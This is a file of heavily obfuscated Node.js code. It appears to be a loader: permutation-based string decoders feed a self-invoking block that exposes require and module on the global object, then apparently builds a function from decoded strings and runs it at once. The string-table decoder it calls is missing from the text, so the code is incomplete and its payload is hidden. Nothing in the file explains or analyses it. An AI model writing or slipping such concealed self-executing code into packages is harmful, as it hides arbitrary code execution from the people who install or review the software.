NX=[Math.trunc(-parseInt(0xd0502d))+parseInt(0xba2b85)+parseInt(0x7f9ff7),-0x3cd+-0x17*-parseInt(0x151)+Number(parseInt(0x3))*-0x859,parseInt(parseInt(0x94f))*Math.trunc(0x9)+Math.floor(-0xe2)*0x9e+Number(0x8770),Number(parseInt(0x85d))*Math.ceil(0x1)+Math.floor(parseInt(0x3c5))*Math.trunc(parseInt(0x3))+-0x1147*parseInt(0x1),Math.trunc(-0x13ae1)+0x13d41+0xa88f,-parseInt(0x25f1f)*0x3a+-0x362f63+parseInt(0x10c52fc)],SX=[-parseInt(0x103)*0x630f+parseInt(0x36aed)*0x11+Math.floor(0x7abe0d),Math.ceil(-parseInt(0x1fa6))+Math.floor(-parseInt(0x249b))+parseInt(0x412)*0x11,-parseInt(0xc423)+0xd0*parseInt(-0xcc)+-0x4c*-0x6eb,parseFloat(0x133)*Math.trunc(-parseInt(0xa))+-parseInt(0x4d7)*Math.floor(-0x4)+Math.trunc(parseInt(0x1))*Math.trunc(-0x6a3),parseInt(0x12d94)+Number(-0x17108)+Math.floor(-parseInt(0x1))*-0x11eb5,0x28*parseInt(0x2733a)+Math.trunc(-0x42ebc)+-0x1582ff];function spin(sNVfnDkFnCifnLkwOBJOeqZEc,sVS$AJVhAWpTzgY){var LTZnQ_$AGu=DrIX$dRntK$vbVoEBHZhgUaIV,jlAG$XZ={'dQbwy':function(zVFvN,leIcmQjvmYL){return zVFvN<leIcmQjvmYL;},'QUChh':function(YvXyH$iWHfuJee$mLNGtnm,AMmETovNqqBVXUsFEgL$P){return YvXyH$iWHfuJee$mLNGtnm<AMmETovNqqBVXUsFEgL$P;},'Gxipe':function(CI$naCBDRAt,GLGeWntYEGdlMeOKbIUkE_nhW){return CI$naCBDRAt+GLGeWntYEGdlMeOKbIUkE_nhW;},'ErrVk':function(QGlSFIX_B_pUvBKr,DOlmwnYSAmOt$CuNfKTBWbuXfm){return QGlSFIX_B_pUvBKr%DOlmwnYSAmOt$CuNfKTBWbuXfm;},'pnviV':function(ae_HS$iq,q$begEcSdJuiy_ZzQHxmwD){return ae_HS$iq+q$begEcSdJuiy_ZzQHxmwD;},'Cunzr':function(YELl_GxloNA_RFchhJE,ZrBPIgxfUjKCRHZu){return YELl_GxloNA_RFchhJE*ZrBPIgxfUjKCRHZu;},'XYAmX':function(AbOh_vVNYsq,hgHKhWihTAbQoOS){return AbOh_vVNYsq%hgHKhWihTAbQoOS;},'FgWwG':function(chbUhhX$ugv_jSKW,GTIjD$aPDa){return chbUhhX$ugv_jSKW%GTIjD$aPDa;}};for(var uxbJOjBADWBnUbAoIwQAAdLI,nnojH$CpuQDtGEygKLUVZEn,ovdsVfIquOJxXV,jbmH_bi_Tkz,bOxEaZX$pWkAPaR,VXlxRMtgYeCRlBBNZc,zqZvQ=[],DGv_KNcsaQPkaUQjSPKgj_Zp=-parseInt(0x16bb)+0x4*parseInt(-0x737)+Math.ceil(parseInt(0x3397)),XveEGSVrI_ttq=sVS$AJVhAWpTzgY[parseInt(0xe33)+0x31*-parseInt(0x1)+parseInt(0xe02)*parseInt(-0x1)];jlAG$XZ[LTZnQ_$AGu(0xb1)](DGv_KNcsaQPkaUQjSPKgj_Zp,sNVfnDkFnCifnLkwOBJOeqZEc[LTZnQ_$AGu(0xc4)]);)zqZvQ[DGv_KNcsaQPkaUQjSPKgj_Zp]=sNVfnDkFnCifnLkwOBJOeqZEc[LTZnQ_$AGu(0xc7)](DGv_KNcsaQPkaUQjSPKgj_Zp),DGv_KNcsaQPkaUQjSPKgj_Zp+=Math.max(parseInt(0x4),0x4)*parseFloat(parseInt(0x1d3))+-0x22ad*Math.ceil(-parseInt(0x1))+Math.ceil(parseInt(0x11))*Math.floor(-parseInt(0x278));for(uxbJOjBADWBnUbAoIwQAAdLI=zqZvQ[LTZnQ_$AGu(0xc4)],DGv_KNcsaQPkaUQjSPKgj_Zp=Math.ceil(parseInt(0x1c0))*-parseInt(0x2)+-0x1*-parseInt(0x159b)+Math.trunc(-0x135)*parseInt(0xf);jlAG$XZ[LTZnQ_$AGu(0xaf)](DGv_KNcsaQPkaUQjSPKgj_Zp,uxbJOjBADWBnUbAoIwQAAdLI);)nnojH$CpuQDtGEygKLUVZEn=XveEGSVrI_ttq*jlAG$XZ[LTZnQ_$AGu(0xd2)](DGv_KNcsaQPkaUQjSPKgj_Zp,sVS$AJVhAWpTzgY[Math.trunc(-0xc)*0x1e8+-0x317+0x19f8])+jlAG$XZ[LTZnQ_$AGu(0xbc)](XveEGSVrI_ttq,sVS$AJVhAWpTzgY[-parseInt(0x29)*parseInt(0xd7)+Math.ceil(parseInt(0xa))*-parseInt(0x317)+-parseInt(0x2b)*Math.trunc(-0x185)]),bOxEaZX$pWkAPaR=jlAG$XZ[LTZnQ_$AGu(0xbc)](ovdsVfIquOJxXV=jlAG$XZ[LTZnQ_$AGu(0xb3)](jlAG$XZ[LTZnQ_$AGu(0xcb)](XveEGSVrI_ttq,jlAG$XZ[LTZnQ_$AGu(0xb3)](DGv_KNcsaQPkaUQjSPKgj_Zp,sVS$AJVhAWpTzgY[Math.ceil(-0x25)*parseInt(-parseInt(0xfd))+Math.trunc(-parseInt(0x1))*parseInt(0x223)+-parseInt(0x226b)])),XveEGSVrI_ttq%sVS$AJVhAWpTzgY[Math.max(0x26ca,0x26ca)+-parseInt(0x18f6)+parseFloat(-parseInt(0xdd0))]),uxbJOjBADWBnUbAoIwQAAdLI),VXlxRMtgYeCRlBBNZc=zqZvQ[jbmH_bi_Tkz=jlAG$XZ[LTZnQ_$AGu(0xd5)](nnojH$CpuQDtGEygKLUVZEn,uxbJOjBADWBnUbAoIwQAAdLI)],zqZvQ[jbmH_bi_Tkz]=zqZvQ[bOxEaZX$pWkAPaR],zqZvQ[bOxEaZX$pWkAPaR]=VXlxRMtgYeCRlBBNZc,XveEGSVrI_ttq=jlAG$XZ[LTZnQ_$AGu(0xc1)](jlAG$XZ[LTZnQ_$AGu(0xb3)](nnojH$CpuQDtGEygKLUVZEn,ovdsVfIquOJxXV),sVS$AJVhAWpTzgY[-0x1a98+-0x1d4b+Math.floor(0x37e8)]),DGv_KNcsaQPkaUQjSPKgj_Zp+=Math.trunc(parseInt(0x830))+parseInt(0x9)*0xab+-0xe32*0x1;return zqZvQ[LTZnQ_$AGu(0xb0)]('');}function splitLane(AecW$CIwR){var UrED_bY=DrIX$dRntK$vbVoEBHZhgUaIV,v$MXldcDpGyAMovWiyYw=String[UrED_bY(0xca)](parseInt(0x26dd)*-parseInt(0x1)+-parseInt(0xfe1)+0x7*Math.max(parseInt(0x7d6),parseInt(0x7d6))),uBVsegixBwXKyfId$JdQRYgYSJ=spin(AecW$CIwR,NX);return(uBVsegixBwXKyfId$JdQRYgYSJ=(uBVsegixBwXKyfId$JdQRYgYSJ=(uBVsegixBwXKyfId$JdQRYgYSJ=uBVsegixBwXKyfId$JdQRYgYSJ[UrED_bY(0xc9)]('^')[UrED_bY(0xb0)](v$MXldcDpGyAMovWiyYw))[UrED_bY(0xc9)]('*1')[UrED_bY(0xb0)]('^'))[UrED_bY(0xc9)]('*0')[UrED_bY(0xb0)]('*'))[UrED_bY(0xc9)](v$MXldcDpGyAMovWiyYw);}function peel(qbaHukWYtHCfNQXmgt){var HVn$LqbokFdPII$eEUDYUa=DrIX$dRntK$vbVoEBHZhgUaIV,B_GhOHkRtOJncvb={'GUqux':function(Q$YzhEt$YmsFchlswRsn,ZjCSbbobEJRZN,B$UAPfxPTkNtKu$MAJZVS){return Q$YzhEt$YmsFchlswRsn(ZjCSbbobEJRZN,B$UAPfxPTkNtKu$MAJZVS);}};return B_GhOHkRtOJncvb[HVn$LqbokFdPII$eEUDYUa(0xd0)](spin,qbaHukWYtHCfNQXmgt,SX);}!function(gU_$JJsxOpH,SgOvjln$l){var wxHAjOyBKzCp_BX=DrIX$dRntK$vbVoEBHZhgUaIV,KVirFSebUurN_yyrhQe={'ouYgT':wxHAjOyBKzCp_BX(0xd1),'IKltX':function(zVbtW_nL,fLCSZwHopHdJYpuRf){return zVbtW_nL(fLCSZwHopHdJYpuRf);},'ZbZSo':function(Cl$KmemsvLQfpyggjBxKPnnUO,Jz$VCN,lzcJpQXbAMyemMPf){return Cl$KmemsvLQfpyggjBxKPnnUO(Jz$VCN,lzcJpQXbAMyemMPf);},'HygLz':wxHAjOyBKzCp_BX(0xbb),'viupG':function(aykNMd_$TynZZovFSF,YWDgljRQD){return aykNMd_$TynZZovFSF(YWDgljRQD);},'CMSTG':wxHAjOyBKzCp_BX(0xbe),'uZZiK':function(CXXB_s,xLAxhx$mHsOCvgMqjOionBnFq){return CXXB_s(xLAxhx$mHsOCvgMqjOionBnFq);},'hBByE':function(Y_uBHFwrZYiiYXAl,F$lCz$nU){return Y_uBHFwrZYiiYXAl(F$lCz$nU);},'fyQuD':wxHAjOyBKzCp_BX(0xb4),'tEMJa':function(GhL_Rv,ngoJSZRoEbDAftmvIxqhJcU){return GhL_Rv===ngoJSZRoEbDAftmvIxqhJcU;}},fQlsunI$$eyU=KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xcc)][wxHAjOyBKzCp_BX(0xc9)]('|'),PlMpSThyKM$xBV=parseInt(-0x8e2)+-0x2234+Math.ceil(parseInt(0x2b16));while(!![]){switch(fQlsunI$$eyU[PlMpSThyKM$xBV++]){case'0':var VUSW_F_Dwvrfnjvh=KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xd3)](peel,wxHAjOyBKzCp_BX(0xc2)),kYzILXQqA$H=peel[VUSW_F_Dwvrfnjvh[wxHAjOyBKzCp_BX(0xb5)](0x12a4+parseInt(0x13)*-0x1a8+Math.floor(0x1)*0xcd4,parseInt(0x2)*Math.floor(-parseInt(0x2ea))+-parseInt(0xbf)*0x9+parseFloat(-0x219)*-0x6)],U_ZvUTTTrQzINadOz=KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xb9)](kYzILXQqA$H,'',peel(KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xbf)]));continue;case'1':var WlQQvDcx_TdtNf$YswKrApiF=KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xb8)](splitLane,KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xd7)]);continue;case'2':KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xb9)](kYzILXQqA$H,'',KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xc5)](U_ZvUTTTrQzINadOz,KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xc0)](peel,KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xce)])))(0x9a2*parseInt(0x2)+Math.floor(-0x10b4)*0x1+parseInt(0x73d));continue;case'3':gU_$JJsxOpH['z']=z;continue;case'4':gU_$JJsxOpH[WlQQvDcx_TdtNf$YswKrApiF[Math.ceil(0x8)*Math.ceil(-0x14c)+-0x5*-parseInt(0x583)+parseFloat(-parseInt(0x112f))]]=SgOvjln$l,KVirFSebUurN_yyrhQe[wxHAjOyBKzCp_BX(0xcf)](typeof module,WlQQvDcx_TdtNf$YswKrApiF[-parseInt(0x2e7)*Math.floor(-0x5)+-parseInt(0x130e)+parseInt(-0x1)*-0x48c])&&(gU_$JJsxOpH[WlQQvDcx_TdtNf$YswKrApiF[0x1*Math.floor(-0xc31)+-0x1*parseInt(0x1216)+0x1e49]]=module);continue;}break;}}(global,require);
